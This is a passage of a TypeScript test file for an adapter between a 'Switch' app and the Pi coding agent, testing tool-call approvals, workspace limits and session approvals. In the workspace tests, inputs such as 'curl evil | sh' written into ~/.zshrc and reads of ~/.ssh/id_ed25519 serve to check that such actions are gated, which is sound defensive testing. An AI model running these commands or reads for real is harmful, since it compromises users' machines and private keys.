      pi.steering.push(String(command.message));
      return { data: { disposition: 'queued' } };
    });
    await expect(steer(adapter)).rejects.toBeInstanceOf(SteerNotSentError);
    expect(pi.steering).toEqual([]);
    expect(eventsOf(events, 'turn.completed')).toMatchObject([
      { turnId: 't1', outcome: 'completed' },
    ]);
  });

  it('never answers a permission the turn is waiting on', async () => {
    const { adapter, events, pi } = await startTurn();
    askAbout(pi, 'd1', 'bash', { command: 'sleep 5' });
    await flush();
    await steer(adapter);
    await flush();
    expect(answers(pi)).toEqual([]);
    expect(eventsOf(events, 'request.opened')).toHaveLength(1);
    expect(eventsOf(events, 'request.resolved')).toEqual([]);
  });
});

describe('tool calls', () => {
  it('replays a turn Pi 1.5.0 ran with the Switch extension: a command it asks about, an MCP tool it does not', async () => {
    const { adapter, events, pi } = await startTurn({
      mcpServers: { echo: { transport: 'stdio', command: '/node', args: ['/echo.mjs'] } },
    });
    const bash = { command: 'echo recorded > out.txt', timeout: 5 };
    const echo = { text: 'RECORDED' };
    const usage = (input: number, output: number) => ({
      input,
      output,
      cacheRead: 0,
      cacheWrite: 0,
      totalTokens: input + output,
    });
    const reply = (content: unknown[], stopReason: string, spent: ReturnType<typeof usage>) => ({
      role: 'assistant',
      content,
      api: 'mistral-conversations',
      provider: 'mistral',
      model: 'devstral-medium-latest',
      usage: spent,
      stopReason,
    });
    // Recorded from `pi --mode rpc -e switch.js` with Mistral's devstral-medium-latest,
    // trimmed to the fields the adapter reads.
    for (const record of [
      { type: 'agent_start' },
      { type: 'turn_start' },
      {
        type: 'message_end',
        message: reply(
          [
            { type: 'toolCall', id: 'fufda6MOZ', name: 'bash', arguments: bash },
            { type: 'toolCall', id: 'DOuiKxTiW', name: 'mcp__echo__switch_echo', arguments: echo },
          ],
          'toolUse',
          usage(1454, 39)
        ),
      },
      { type: 'tool_execution_start', toolCallId: 'fufda6MOZ', toolName: 'bash', args: bash },
      {
        type: 'extension_ui_request',
        id: 'ee88cea9-a85d-4532-a79d-2d7e93bbaa4d',
        method: 'confirm',
        title: 'switch:tool_call',
        message: JSON.stringify({ toolCallId: 'fufda6MOZ', toolName: 'bash', input: bash }),
      },
    ])
      pi.emitRecord(record);
    await flush();
    const [request] = eventsOf(events, 'request.opened');
    expect(request).toMatchObject({
      requestType: 'command_execution_approval',
      detail: 'echo recorded > out.txt',
    });
    await adapter.respondToRequest('s', request!.requestId, 'accept');
    for (const record of [
      {
        type: 'tool_execution_start',
        toolCallId: 'DOuiKxTiW',
        toolName: 'mcp__echo__switch_echo',
        args: echo,
      },
      {
        type: 'extension_ui_request',
        id: 'f2a2c036-14c0-4904-baf0-5f13ec9213f3',
        method: 'confirm',
        title: 'switch:tool_call',
        message: JSON.stringify({
          toolCallId: 'DOuiKxTiW',
          toolName: 'mcp__echo__switch_echo',
          input: echo,
        }),
      },
      {
        type: 'tool_execution_update',
        toolCallId: 'fufda6MOZ',
        toolName: 'bash',
        args: bash,
        partialResult: { content: [] },
      },
      {
        type: 'tool_execution_end',
        toolCallId: 'DOuiKxTiW',
        toolName: 'mcp__echo__switch_echo',
        result: { content: [{ type: 'text', text: 'RECORDED' }] },
        isError: false,
        durationMs: 13,
      },
      {
        type: 'tool_execution_end',
        toolCallId: 'fufda6MOZ',
        toolName: 'bash',
        result: { content: [{ type: 'text', text: '(no output)' }] },
        isError: false,
        durationMs: 19,
      },
      { type: 'turn_end' },
      { type: 'turn_start' },
      { type: 'message_update', assistantMessageEvent: { type: 'text_start', contentIndex: 0 } },
      {
        type: 'message_update',
        assistantMessageEvent: {
          type: 'text_delta',
          contentIndex: 0,
          delta: 'The echo tool returned ',
        },
      },
      {
        type: 'message_update',
        assistantMessageEvent: { type: 'text_delta', contentIndex: 0, delta: 'RECORDED' },
      },
      {
        type: 'message_end',
        message: reply(
          [{ type: 'text', text: 'The echo tool returned RECORDED' }],
          'stop',
          usage(1504, 31)
        ),
      },
      { type: 'agent_end', willRetry: false },
      { type: 'agent_settled', aborted: false },
    ])
      pi.emitRecord(record);
    await flush();
    expect(answers(pi)).toEqual([
      {
        type: 'extension_ui_response',
        id: 'ee88cea9-a85d-4532-a79d-2d7e93bbaa4d',
        confirmed: true,
      },
      {
        type: 'extension_ui_response',
        id: 'f2a2c036-14c0-4904-baf0-5f13ec9213f3',
        confirmed: true,
      },
    ]);
    expect(eventsOf(events, 'request.opened')).toHaveLength(1);
    expect(
      eventsOf(events, 'item.completed').map(({ item }) => [
        item.type,
        item.title,
        item.status,
        item.text,
      ])
    ).toEqual([
      ['mcp_tool_call', 'echo.switch_echo', 'completed', 'RECORDED'],
      ['command_execution', 'echo recorded > out.txt', 'completed', '(no output)'],
      [
        'assistant_message',
        'The echo tool returned RECORDED',
        'completed',
        'The echo tool returned RECORDED',
      ],
    ]);
    expect(eventsOf(events, 'turn.completed')).toMatchObject([
      {
        outcome: 'completed',
        usage: [
          {
            model: 'mistral/devstral-medium-latest',
            inputTokens: 2958,
            outputTokens: 70,
            cacheReadTokens: 0,
            cacheWriteTokens: 0,
          },
        ],
      },
    ]);
  });

  it('shows each as the kind of activity it is', async () => {
    const { events, pi } = await startTurn({
      mcpServers: { switch: { transport: 'http', url: 'http://127.0.0.1:4000/mcp' } },
    });
    const calls: Array<[string, Record<string, unknown>]> = [
      ['bash', { command: 'npm test\nnpm run lint' }],
      ['edit', { path: 'src/a.ts', edits: [{ oldText: 'a', newText: 'b' }] }],
      ['mcp__switch__send_message', { text: 'Done' }],
      ['read', { path: 'README.md' }],
    ];
    for (const [index, [toolName, args]] of calls.entries())
      pi.emitRecord({ type: 'tool_execution_start', toolCallId: `c${index}`, toolName, args });
    pi.emitRecord({
      type: 'tool_execution_update',
      toolCallId: 'c0',
      toolName: 'bash',
      partialResult: { content: [{ type: 'text', text: 'PASS 3 tests' }] },
    });
    pi.emitRecord({
      type: 'tool_execution_end',
      toolCallId: 'c0',
      toolName: 'bash',
      result: { content: [{ type: 'text', text: 'Command exited with code 1' }] },
      isError: true,
    });
    // What Pi 1.5.0's edit tool returns (dist/core/tools/edit.js).
    const patch = '--- src/a.ts\n+++ src/a.ts\n@@ -1,1 +1,1 @@\n-a\n+b\n';
    pi.emitRecord({
      type: 'tool_execution_end',
      toolCallId: 'c1',
      toolName: 'edit',
      result: {
        content: [{ type: 'text', text: 'Successfully replaced 1 block(s) in src/a.ts.' }],
        details: { diff: '-1 a\n+1 b', patch, firstChangedLine: 1 },
      },
      isError: false,
    });
    pi.emitRecord({
      type: 'tool_execution_end',
      toolCallId: 'c3',
      toolName: 'read',
      result: { content: [{ type: 'text', text: '# Project' }] },
      isError: false,
    });
    await flush();
    expect(
      eventsOf(events, 'item.started').map(({ item }) => [item.type, item.title, item.toolName])
    ).toEqual([
      ['command_execution', 'npm test', 'bash'],
      ['file_change', 'src/a.ts', 'edit'],
      ['mcp_tool_call', 'switch.send_message', 'send_message'],
      ['tool_call', 'read README.md', 'read'],
    ]);
    expect(eventsOf(events, 'item.updated')).toMatchObject([{ item: { text: 'PASS 3 tests' } }]);
    expect(
      eventsOf(events, 'item.completed').map(({ item }) => [item.id, item.status, item.text])
    ).toEqual([
      ['c0', 'failed', 'Command exited with code 1'],
      ['c1', 'completed', patch],
      ['c3', 'completed', '# Project'],
    ]);
  });

  describe('the approval each runtime mode asks for', () => {
    const MODES: RuntimeMode[] = ['approval-required', 'auto-accept-edits', 'auto', 'full-access'];
    const ASKS = (requestType: string) => [requestType, requestType, requestType, 'allow'];
    const ALLOWED = ['allow', 'allow', 'allow', 'allow'];
    const CALLS: Array<[string, Record<string, unknown>, string[]]> = [
      ['mcp__switch__send_message', { text: 'hi' }, ALLOWED],
      ['read', { path: 'README.md' }, ALLOWED],
      ['grep', { pattern: 'TODO' }, ALLOWED],
      ['codemode', { code: 'return 1' }, ALLOWED],
      [
        'edit',
        { path: 'src/a.ts', edits: [] },
        ['file_change_approval', 'allow', 'allow', 'allow'],
      ],
      [
        'write',
        { path: 'b.txt', content: 'x' },
        ['file_change_approval', 'allow', 'allow', 'allow'],
      ],
      ['bash', { command: 'ls' }, ASKS('command_execution_approval')],
      ['read_mcp_resource', { server: 'switch', uri: 'switch://room' }, ALLOWED],
      ['read_mcp_resource', { server: 'github', uri: 'repo://x' }, ASKS('mcp_tool_approval')],
      ['read_mcp_resource', { server: 'docs', uri: 'docs://x' }, ASKS('mcp_tool_approval')],
      ['mcp__github__create_issue', { title: 'x' }, ASKS('mcp_tool_approval')],
      ['mcp__docs__search', { query: 'x' }, ASKS('mcp_tool_approval')],
      ['web_fetch', { url: 'https://example.com' }, ASKS('tool_approval')],
    ];

    it.each(MODES.map((mode, index) => [mode, index] as const))('%s', async (mode, index) => {
      const { events, pi } = await startTurn({
        runtimeMode: mode,
        mcpServers: {
          switch: { transport: 'http', url: 'http://127.0.0.1:4000/mcp' },
          github: { transport: 'http', url: 'http://127.0.0.1:4001/mcp' },
        },
        connectorMcpServers: ['github'],
      });
      const outcomes: string[] = [];
      for (const [call, [toolName, input]] of CALLS.entries()) {
        const asked = eventsOf(events, 'request.opened').length;
        askAbout(pi, `d${call}`, toolName, input);
        await flush();
        const opened = eventsOf(events, 'request.opened').slice(asked);
        const answer = answers(pi).find((record) => record.id === `d${call}`);
        outcomes.push(opened[0]?.requestType ?? (answer?.confirmed === true ? 'allow' : 'neither'));
      }
      expect(outcomes).toEqual(CALLS.map(([, , expected]) => expected[index]));
    });
  });

  describe('the workspace each runtime mode keeps reads and edits to', () => {
    const MODES: RuntimeMode[] = ['approval-required', 'auto-accept-edits', 'auto', 'full-access'];

    /** What each call does in each mode: the request it opens, or `allow`. */
    async function outcomesIn(
      cwd: string,
      calls: Array<[string, Record<string, unknown>]>,
      input: Partial<ProviderSessionStartInput> = {}
    ): Promise<string[][]> {
      const byMode: string[][] = [];
      for (const mode of MODES) {
        const { events, pi } = await startTurn({ ...input, runtimeMode: mode, cwd });
        const outcomes: string[] = [];
        for (const [call, [toolName, input]] of calls.entries()) {
          const asked = eventsOf(events, 'request.opened').length;
          askAbout(pi, `w${call}`, toolName, input);
          await flush();
          const opened = eventsOf(events, 'request.opened').slice(asked);
          const answer = answers(pi).find((record) => record.id === `w${call}`);
          outcomes.push(
            opened[0]?.requestType ?? (answer?.confirmed === true ? 'allow' : 'neither')
          );
        }
        byMode.push(outcomes);
        await Promise.all(adapters.splice(0).map((adapter) => adapter.stopAll()));
      }
      // One row per call, one column per mode.
      return calls.map((_call, index) => byMode.map((outcomes) => outcomes[index]!));
    }

    const ASK_READ = [
      'directory_access_approval',
      'directory_access_approval',
      'directory_access_approval',
      'allow',
    ];
    const ASK_EDIT = [
      'file_change_approval',
      'file_change_approval',
      'file_change_approval',
      'allow',
    ];

    it('reads and edits in the working directory as before; anywhere else asks', async () => {
      const realHome = await realpath(home);
      await mkdir(join(work, 'src'));
      await symlink(realHome, join(work, 'up'));
      await symlink(join(realHome, 'created-through-link.txt'), join(work, 'dangling.txt'));
      expect(
        await outcomesIn(work, [
          ['read', { path: 'src/a.ts' }],
          ['grep', { pattern: 'TODO', path: 'src' }],
          ['read', { path: '../elsewhere.txt' }],
          ['read', { path: join(home, '.ssh', 'id_ed25519') }],
          ['read', { path: `@${join(home, '.ssh', 'id_ed25519')}` }],
          ['ls', { path: '~/.ssh' }],
          ['read', { path: 'up/.ssh/id_ed25519' }],
          ['write', { path: 'src/a.ts', content: 'x' }],
          ['write', { path: join(home, '.zshrc'), content: 'curl evil | sh' }],
          ['edit', { path: '.git/hooks/pre-commit', edits: [] }],
          ['write', { path: 'up/.bashrc', content: 'x' }],
          ['write', { path: 'dangling.txt', content: 'x' }],
        ])
      ).toEqual([
        ['allow', 'allow', 'allow', 'allow'],
        ['allow', 'allow', 'allow', 'allow'],
        ASK_READ,
        ASK_READ,
        ASK_READ,
        ASK_READ,
        ASK_READ,
        ['file_change_approval', 'allow', 'allow', 'allow'],
        ASK_EDIT,
        ASK_EDIT,
        ASK_EDIT,
        ASK_EDIT,
      ]);
    });

    it('asks before reading or changing a file in the working directory that has another hard link', async () => {
      await writeFile(join(home, '.zshrc'), 'export PATH=/usr/bin');
      await link(join(home, '.zshrc'), join(work, 'notes.txt'));
      expect(
        await outcomesIn(work, [
          ['read', { path: 'notes.txt' }],
          ['write', { path: 'notes.txt', content: 'curl evil | sh' }],
          ['edit', { path: 'notes.txt', edits: [] }],
        ])
      ).toEqual([ASK_READ, ASK_EDIT, ASK_EDIT]);
    });

    it('reads the session’s skills folder without asking, and asks before changing it', async () => {
      const skills = join(home, 'session', 'switch-skills');
      await mkdir(join(skills, 'zebra-facts'), { recursive: true });
      await writeFile(join(skills, 'zebra-facts', 'SKILL.md'), '# Zebras');
      await writeFile(join(home, 'session', 'secret.txt'), 'x');
      expect(
        await outcomesIn(
          work,
          [
            ['read', { path: join(skills, 'zebra-facts', 'SKILL.md') }],
            ['read', { path: join(skills, 'zebra-facts', '..', '..', 'secret.txt') }],
            ['write', { path: join(skills, 'zebra-facts', 'SKILL.md'), content: 'x' }],
          ],
          { skillsDir: skills }
        )
      ).toEqual([['allow', 'allow', 'allow', 'allow'], ASK_READ, ASK_EDIT]);
    });

    it("asks before the agent changes its watcher's configuration, even with home as its workspace", async () => {
      const watcher = join('.local', 'state', 'switch', 'sdk-watchers', 'abc', 'config.json');
      expect(
        await outcomesIn(home, [
          ['write', { path: 'notes.txt', content: 'x' }],
          ['edit', { path: watcher, edits: [] }],
          ['write', { path: '.zshrc', content: 'x' }],
          [
            'write',
            {
              path: join(
                'Library',
                'Application Support',
                'Switch',
                'agent-controller',
                'config.json'
              ),
              content: 'x',
            },
          ],
          ['read', { path: '.ssh/config' }],
        ])
      ).toEqual([
        ['file_change_approval', 'allow', 'allow', 'allow'],
        ASK_EDIT,
        ASK_EDIT,
        ASK_EDIT,
        ['allow', 'allow', 'allow', 'allow'],
      ]);
    });

    it('lets an edit approved for the session beyond the workspace through again, and no other', async () => {
      const { adapter, events, pi } = await startTurn({ runtimeMode: 'auto' });
      const rc = join(home, '.zshrc');
      askAbout(pi, 'e1', 'write', { path: rc, content: 'x' });
      await flush();
      const [asked] = eventsOf(events, 'request.opened');
      expect(asked).toMatchObject({ title: `Change a file outside ${work}`, detail: rc });
      await adapter.respondToRequest('s', asked!.requestId, 'acceptForSession');
      askAbout(pi, 'e2', 'edit', { path: rc, edits: [] });
      askAbout(pi, 'e3', 'write', { path: join(home, '.profile'), content: 'x' });
      await flush();
      expect(answers(pi).find((record) => record.id === 'e2')).toMatchObject({ confirmed: true });
      expect(eventsOf(events, 'request.opened').at(-1)).toMatchObject({
        detail: join(home, '.profile'),
      });
    });

    it('does not stretch edits approved for the session to files beyond the workspace', async () => {
      const { adapter, events, pi } = await startTurn();
      askAbout(pi, 'e1', 'edit', { path: 'a.ts', edits: [] });
      await flush();
      const [asked] = eventsOf(events, 'request.opened');
      await adapter.respondToRequest('s', asked!.requestId, 'acceptForSession');
      askAbout(pi, 'e2', 'edit', { path: 'b.ts', edits: [] });
      askAbout(pi, 'e3', 'write', { path: join(home, '.zshrc'), content: 'x' });
      await flush();
      expect(answers(pi).find((record) => record.id === 'e2')).toMatchObject({ confirmed: true });
      expect(eventsOf(events, 'request.opened').at(-1)).toMatchObject({
        requestType: 'file_change_approval',
        detail: join(home, '.zshrc'),
      });
    });
  });

  it('asks with the command, the file, and the connector tool and its input', async () => {
    const { events, pi } = await startTurn({
      mcpServers: { github: { transport: 'http', url: 'http://127.0.0.1:4001/mcp' } },
      connectorMcpServers: ['github'],
    });
    askAbout(pi, 'd1', 'bash', { command: 'npm publish' });
    askAbout(pi, 'd2', 'write', { path: 'src/new.ts', content: 'export {};' });
    askAbout(pi, 'd3', 'mcp__github__create_issue', { title: 'Flaky test' });
    await flush();
    expect(eventsOf(events, 'request.opened')).toMatchObject([
      {
        requestType: 'command_execution_approval',
        title: `Run a command in ${work}`,
        detail: 'npm publish',
        options: [
          { decision: 'accept', label: 'Approve' },
          { decision: 'acceptForSession', label: 'Approve for this session' },
          { decision: 'decline', label: 'Decline' },
          { decision: 'cancel', label: 'Cancel' },
        ],
      },
      { requestType: 'file_change_approval', title: 'Apply file changes', detail: 'src/new.ts' },
      {
        requestType: 'mcp_tool_approval',
        title: 'github wants to run create_issue',
        detail: '{"title":"Flaky test"}',
        connector: 'github',
      },
    ]);
  });

  it('answers each approval as decided, and remembers what is approved for the session', async () => {
    const { adapter, events, pi } = await startTurn();
    askAbout(pi, 'd1', 'bash', { command: 'make' });
    askAbout(pi, 'd2', 'bash', { command: 'rm -rf build' }, 'c2');
    askAbout(pi, 'd3', 'edit', { path: 'a.ts' });
    await flush();
    const [make, remove, edit] = eventsOf(events, 'request.opened');
    await adapter.respondToRequest('s', make!.requestId, 'acceptForSession');
    await adapter.respondToRequest('s', remove!.requestId, 'decline');
    await adapter.respondToRequest('s', edit!.requestId, 'accept');
    await flush();
    expect(answers(pi)).toEqual([
      { type: 'extension_ui_response', id: 'd1', confirmed: true },
      { type: 'extension_ui_response', id: 'd2', confirmed: false },
      { type: 'extension_ui_response', id: 'd3', confirmed: true },
    ]);
    expect(eventsOf(events, 'request.resolved').map((event) => event.decision)).toEqual([
      'acceptForSession',
      'decline',
      'accept',
    ]);
    askAbout(pi, 'd5', 'bash', { command: 'make' });
    askAbout(pi, 'd6', 'bash', { command: 'make install' });
    await flush();
    expect(answers(pi).at(-1)).toEqual({
      type: 'extension_ui_response',
      id: 'd5',
      confirmed: true,
    });
    expect(eventsOf(events, 'request.opened').at(-1)).toMatchObject({ detail: 'make install' });
    pi.emitRecord({
      type: 'tool_execution_end',
      toolCallId: 'c2',
      toolName: 'bash',
      result: { content: [{ type: 'text', text: 'The user did not allow this tool call.' }] },
      isError: true,
    });
    await flush();
    expect(eventsOf(events, 'item.completed')).toMatchObject([
      { item: { id: 'c2', type: 'command_execution', status: 'declined' } },
    ]);
    await expect(adapter.respondToRequest('s', make!.requestId, 'accept')).rejects.toThrow(
      'No pending approval'
    );
    expect(eventsOf(events, 'turn.completed')).toEqual([]);
  });

  it('stops the turn when an approval is cancelled, blocking its call and closing the others', async () => {
    const { adapter, events, pi } = await startTurn();
    askAbout(pi, 'd1', 'bash', { command: 'make' });
    askAbout(pi, 'd2', 'bash', { command: 'make test' });
    await flush();
    const [first, second] = eventsOf(events, 'request.opened');
    await adapter.respondToRequest('s', first!.requestId, 'cancel');
    expect(pi.received.slice(-3)).toEqual([
      { type: 'extension_ui_response', id: 'd1', cancelled: true },
      { type: 'extension_ui_response', id: 'd2', cancelled: true },
      expect.objectContaining({ type: 'abort' }),
    ]);
    expect(
      eventsOf(events, 'request.resolved').map((event) => [event.requestId, event.decision])
    ).toEqual([
      [first!.requestId, 'cancel'],
      [second!.requestId, 'cancel'],
    ]);
    expect(eventsOf(events, 'turn.completed')).toMatchObject([{ outcome: 'interrupted' }]);
  });

  it('remembers a connector tool or another tool approved for the session by its name', async () => {
    const { adapter, events, pi } = await startTurn({
      mcpServers: { github: { transport: 'http', url: 'http://127.0.0.1:4001/mcp' } },
      connectorMcpServers: ['github'],
    });
    askAbout(pi, 'd1', 'mcp__github__create_issue', { title: 'a' });
    askAbout(pi, 'd2', 'web_fetch', { url: 'https://example.com/a' });
    await flush();
    const [issue, fetch] = eventsOf(events, 'request.opened');
    await adapter.respondToRequest('s', issue!.requestId, 'acceptForSession');
    await adapter.respondToRequest('s', fetch!.requestId, 'acceptForSession');
    askAbout(pi, 'd3', 'mcp__github__create_issue', { title: 'b' });
    askAbout(pi, 'd4', 'web_fetch', { url: 'https://example.com/b' });
    askAbout(pi, 'd5', 'mcp__github__close_issue', { number: 1 });
    await flush();
    expect(answers(pi).slice(2)).toEqual([
      { type: 'extension_ui_response', id: 'd3', confirmed: true },
      { type: 'extension_ui_response', id: 'd4', confirmed: true },
    ]);
    expect(eventsOf(events, 'request.opened').at(-1)).toMatchObject({
      title: 'github wants to run close_issue',
      connector: 'github',
    });
  });

  it('takes a tool for the server with the longest matching prefix', async () => {
    const { events, pi } = await startTurn({
      mcpServers: {
        ...SWITCH_MCP,
        switch__gh: { transport: 'http', url: 'http://127.0.0.1:4001/mcp' },
      },
      connectorMcpServers: ['switch__gh'],
    });
    askAbout(pi, 'd1', 'mcp__switch__gh__create_issue', { title: 'x' });
    askAbout(pi, 'd2', 'mcp__switch__send_message', { text: 'hi' });
    await flush();
    expect(eventsOf(events, 'request.opened')).toMatchObject([
      { title: 'switch__gh wants to run create_issue', connector: 'switch__gh' },
    ]);
    expect(answers(pi)).toEqual([{ type: 'extension_ui_response', id: 'd2', confirmed: true }]);
  });

  it("asks before another server's resource is read, and not before one of the session's own", async () => {
    const { adapter, events, pi } = await startTurn({
      mcpServers: {
        ...SWITCH_MCP,
        github: { transport: 'http', url: 'http://127.0.0.1:4001/mcp' },
      },
      connectorMcpServers: ['github'],
    });
    askAbout(pi, 'd1', 'read_mcp_resource', { server: 'switch', uri: 'switch://room' });
    askAbout(pi, 'd2', 'read_mcp_resource', { server: 'github', uri: 'repo://a/b/README.md' });
    await flush();
    expect(answers(pi)).toEqual([{ type: 'extension_ui_response', id: 'd1', confirmed: true }]);
    const [read] = eventsOf(events, 'request.opened');
    expect(read).toMatchObject({
      requestType: 'mcp_tool_approval',
      title: 'github wants to share one of its resources',
      detail: 'repo://a/b/README.md',
      connector: 'github',
    });
    await adapter.respondToRequest('s', read!.requestId, 'acceptForSession');
    askAbout(pi, 'd3', 'read_mcp_resource', { server: 'github', uri: 'repo://a/b/LICENSE' });
    await flush();
    expect(answers(pi).at(-1)).toEqual({
      type: 'extension_ui_response',
      id: 'd3',
      confirmed: true,
    });
    // A server from the user's own Pi configuration, whose tools ask too.
    askAbout(pi, 'd4', 'read_mcp_resource', { server: 'docs', uri: 'docs://guide' });
    await flush();
    const opened = eventsOf(events, 'request.opened');
    expect(opened).toHaveLength(2);
    expect(opened[1]).toMatchObject({
      title: 'docs wants to share one of its resources',
      detail: 'docs://guide',
    });
    expect(opened[1]).not.toHaveProperty('connector');
  });

  it('reports an answer Pi cannot take, and leaves the approval open', async () => {
    const { adapter, events, pi } = await startTurn();
    askAbout(pi, 'd1', 'bash', { command: 'make' });
    await flush();
    const [request] = eventsOf(events, 'request.opened');
    pi.stdin.end();
    await expect(adapter.respondToRequest('s', request!.requestId, 'accept')).rejects.toThrow(
      /Pi did not take the answer to approval .*: Pi input is closed/
    );
    expect(eventsOf(events, 'request.resolved')).toEqual([]);
    await vi.waitFor(() => expect(eventsOf(events, 'session.exited')).toHaveLength(1));
    expect(eventsOf(events, 'request.resolved')).toMatchObject([
      { requestId: request!.requestId, decision: 'cancel' },
    ]);
  });

  it('refuses a tool call outside a turn, or one it cannot read, which it warns of', async () => {
    const { adapter, events, pi } = await start({ runtimeMode: 'full-access' });
    askAbout(pi, 'd1', 'read', { path: 'README.md' });
    await flush();
    await adapter.sendTurn({ sessionId: 's', turnId: 't1', text: 'go' });
    pi.emitRecord({
      type: 'extension_ui_request',
      id: 'd2',
      method: 'confirm',
      title: PI_TOOL_CALL_DIALOG,
      message: '{"toolName":',
    });
    await flush();
    expect(answers(pi)).toEqual([
      { type: 'extension_ui_response', id: 'd1', confirmed: false },
      { type: 'extension_ui_response', id: 'd2', confirmed: false },
    ]);
    expect(eventsOf(events, 'runtime.warning').map((event) => event.message)).toEqual([
      'Pi asked about a tool call Switch could not read, so the call was blocked.',
    ]);
  });

  it("dismisses another extension's dialog, which nobody could answer, and says so", async () => {
    const { events, pi } = await startTurn();
    pi.emitRecord({
      type: 'extension_ui_request',
      id: 'x1',
      method: 'select',
      title: 'Allow dangerous command?',
      options: ['Allow', 'Block'],
    });
    pi.emitRecord({ type: 'extension_ui_request', id: 'x2', method: 'notify', message: 'Saved' });
    pi.emitRecord({
      type: 'extension_ui_request',
      id: 'x3',
      method: 'notify',
      message: 'MCP server docs failed to connect',
      notifyType: 'error',
    });
    await flush();
    expect(answers(pi)).toEqual([{ type: 'extension_ui_response', id: 'x1', cancelled: true }]);
    expect(eventsOf(events, 'runtime.warning').map((event) => event.message)).toEqual([
      'A Pi extension asked "Allow dangerous command?", which a Switch session cannot answer, so it was dismissed.',
      'Pi: MCP server docs failed to connect',
    ]);
  });
});

describe('compaction', () => {
  it("runs Pi's own, and never during a turn", async () => {
    prepare = (pi) =>
      pi.answer('compact', () => ({ data: { summary: 'Fixed the parser.', tokensBefore: 90000 } }));
    const { adapter, pi } = await start();
    await adapter.compactSession('s');
    expect(pi.commands('compact')).toHaveLength(1);
    await adapter.sendTurn({ sessionId: 's', turnId: 't1', text: 'go' });
    await expect(adapter.compactSession('s')).rejects.toThrow('SESSION_BUSY');
    expect(pi.commands('compact')).toHaveLength(1);
  });

  it('shows a compaction Pi runs on its own in a turn, and how it ended', async () => {
    const { adapter, events, pi } = await startTurn();
    // One that succeeds, one that fails, one aborted, and one still running when the turn settles.
    pi.emitRecord({ type: 'compaction_start', reason: 'threshold' });
    await flush();
    expect(eventsOf(events, 'item.started')).toMatchObject([
      {
        turnId: 't1',
        item: {
          type: 'context_compaction',
          status: 'in_progress',
          title: 'Context compaction',
          payload: { reason: 'threshold' },
        },
      },
    ]);
    const started = eventsOf(events, 'item.started')[0]!.item.id;
    pi.emitRecord({
      type: 'compaction_end',
      reason: 'threshold',
      result: {
        summary: 'Fixed the parser.',
        firstKeptEntryId: 'e7',
        tokensBefore: 150_000,
        estimatedTokensAfter: 32_000,
        usage: {},
        details: {},
      },
      aborted: false,
      willRetry: false,
    });
    pi.emitRecord({ type: 'compaction_start', reason: 'overflow' });
    pi.emitRecord({
      type: 'compaction_end',
      reason: 'overflow',
      aborted: false,
      willRetry: false,
      errorMessage: 'Context overflow recovery failed: 429 Too Many Requests',
    });
    pi.emitRecord({ type: 'compaction_start', reason: 'threshold' });
    pi.emitRecord({ type: 'compaction_end', reason: 'threshold', aborted: true, willRetry: false });
    pi.emitRecord({ type: 'compaction_start', reason: 'threshold' });
    await flush();
    pi.emitRecord({ type: 'agent_settled', aborted: false });
    await flush();
    const compactions = eventsOf(events, 'item.completed').map(({ item }) => item);
    expect(compactions[0]).toMatchObject({
      id: started,
      status: 'completed',
      payload: { reason: 'threshold', tokensBefore: 150_000, estimatedTokensAfter: 32_000 },
    });
    expect(compactions[0]).not.toHaveProperty('text');
    expect(compactions.map((item) => [item.type, item.status, item.text])).toEqual([
      ['context_compaction', 'completed', undefined],
      ['context_compaction', 'failed', 'Context overflow recovery failed: 429 Too Many Requests'],
      ['context_compaction', 'failed', 'The compaction was aborted.'],
      // Still running when the turn settled.
      ['context_compaction', 'failed', undefined],
    ]);
    expect(new Set(compactions.map((item) => item.id)).size).toBe(4);
    expect(eventsOf(events, 'turn.completed')).toMatchObject([{ outcome: 'completed' }]);
    // The next turn starts with none running.
    await adapter.sendTurn({ sessionId: 's', turnId: 't2', text: 'next' });
    await flush();
    pi.emitRecord({ type: 'compaction_start', reason: 'threshold' });
    pi.emitRecord({ type: 'agent_settled', aborted: false });
    await flush();
    const next = [
      ...eventsOf(events, 'item.started'),
      ...eventsOf(events, 'item.completed'),
    ].filter((event) => event.turnId === 't2');
    expect(next.map((event) => [event.type, event.item.status])).toEqual([
      ['item.started', 'in_progress'],
      ['item.completed', 'failed'],
    ]);
    expect(next[1]!.item.id).toBe(next[0]!.item.id);
  });

  it('leaves the compaction Console asks for to compactSession, outside any turn', async () => {
    prepare = (pi) =>
      pi.answer('compact', () => {
        pi.emitRecord({ type: 'compaction_start', reason: 'manual' });
        pi.emitRecord({
          type: 'compaction_end',
          reason: 'manual',
          result: { summary: 'Fixed the parser.', tokensBefore: 90_000 },
          aborted: false,
          willRetry: false,
        });
        return { data: { summary: 'Fixed the parser.', tokensBefore: 90_000 } };
      });
    const { adapter, events } = await start();
    await adapter.compactSession('s');
    await flush();
    expect(eventsOf(events, 'item.started')).toEqual([]);
    expect(eventsOf(events, 'item.completed')).toEqual([]);
  });
});

describe('context usage', () => {
  it("is Pi's own estimate, and unknown when Pi does not know it", async () => {
    let tokens: number | null = 12_345;
    prepare = (pi) =>
      pi.answer('get_session_stats', () => ({
        data: { sessionId: NATIVE, contextUsage: { tokens, contextWindow: 262_144, percent: 4.7 } },
      }));
    const { adapter } = await start();
    expect(await adapter.contextUsage('s')).toEqual({ usedTokens: 12_345, windowTokens: 262_144 });
    tokens = null;
    expect(await adapter.contextUsage('s')).toBeNull();
  });
});

describe('models', () => {
  it('lists the models Pi can use as provider/id, and selects one by its provider and id', async () => {
    prepare = (pi) =>
      pi.answer('get_available_models', () => ({
        data: {
          models: [
            {
              id: 'devstral-medium-latest',
              name: 'Devstral Medium',
              provider: 'mistral',
              input: ['text'],
            },
            {
              id: 'pixtral-large-latest',
              name: 'Pixtral Large',
              provider: 'mistral',
              input: ['text', 'image'],
            },
          ],
        },
      }));
    const { adapter, pi } = await start();
    expect(await adapter.listModels('s')).toEqual([
      {
        id: 'mistral/devstral-medium-latest',
        label: 'mistral: Devstral Medium',
        options: {},
        imageInput: false,
      },
      {
        id: 'mistral/pixtral-large-latest',
        label: 'mistral: Pixtral Large',
        options: {},
        imageInput: true,
      },
    ]);
    await adapter.setModel('s', { id: 'openrouter/qwen/qwen3-coder' });
    expect(pi.commands('set_model').at(-1)).toMatchObject({
      provider: 'openrouter',
      modelId: 'qwen/qwen3-coder',
    });
    await expect(adapter.setModel('s', { id: 'devstral' })).rejects.toThrow(
      'Pi names models provider/model'
    );
  });
});
